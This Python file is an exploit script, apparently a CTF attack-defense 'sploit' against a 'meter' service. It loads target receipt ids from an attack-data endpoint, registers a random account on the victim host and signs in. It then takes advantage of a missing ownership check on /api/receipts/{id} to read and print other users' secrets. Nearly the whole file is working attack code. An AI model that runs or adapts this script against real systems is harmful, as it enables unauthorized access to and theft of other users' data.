import json
import os
import re
import sys
import urllib.error
import urllib.request

URL = os.environ.get("ATTACK_DATA_URL", "http://127.0.0.1:8083/attack_data")
SERVICE = "meter"
READING = re.compile(r"^[1-9][0-9]*$")


def call(base, method, path, body=None, token=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(base + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("X-Session", token)
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status, json.loads(resp.read() or b"{}")
    except urllib.error.HTTPError as err:
        return err.code, json.loads(err.read() or b"{}")


def main(argv):
    if len(argv) < 1:
        print("usage: sploit.py <victim address> [--port N]", file=sys.stderr)
        return 1
    victim = argv[0]
    port = 18003
    if "--port" in argv:
        port = int(argv[argv.index("--port") + 1])
    base = f"http://{victim}:{port}"
    try:
        with urllib.request.urlopen(URL, timeout=10) as resp:
            data = json.loads(resp.read())
    except (urllib.error.URLError, OSError, ValueError) as err:
        print(f"cannot read the attack data: {err}", file=sys.stderr)
        return 1
    records = data.get(SERVICE, {}).get(victim, [])
    if not isinstance(records, list):
        records = []
    username = f"sploit-{os.urandom(6).hex()}"
    password = os.urandom(12).hex()
    try:
        status, _ = call(base, "POST", "/api/accounts",
                         {"account": username, "password": password})
        if status not in (201, 409):
            print(f"cannot register the sploit account: {status}", file=sys.stderr)
            return 1
        status, session = call(base, "POST", "/api/session",
                               {"account": username, "password": password})
        if status != 200 or "token" not in session:
            print(f"cannot sign in as the sploit account: {status}", file=sys.stderr)
            return 1
        token = session["token"]
        stolen = 0
        for record in records:
            if not isinstance(record, dict):
                continue
            receipt_id = record.get("receipt_id")
            if not isinstance(receipt_id, int) or isinstance(receipt_id, bool):
                continue
            if not READING.match(str(receipt_id)):
                continue
            # The receipt answers any signed-in account, so the sploit
            # reads the secret of the victim without its credentials.
            status, receipt = call(base, "GET", f"/api/receipts/{receipt_id}",
                                   token=token)
            if status != 200 or not isinstance(receipt, dict) or not isinstance(receipt.get("secret"), str):
                continue
            print(receipt["secret"])
            stolen += 1
    except (urllib.error.URLError, OSError) as err:
        print(f"cannot reach {victim}: {err}", file=sys.stderr)
        return 1
    if not stolen:
        print("no flag stolen", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
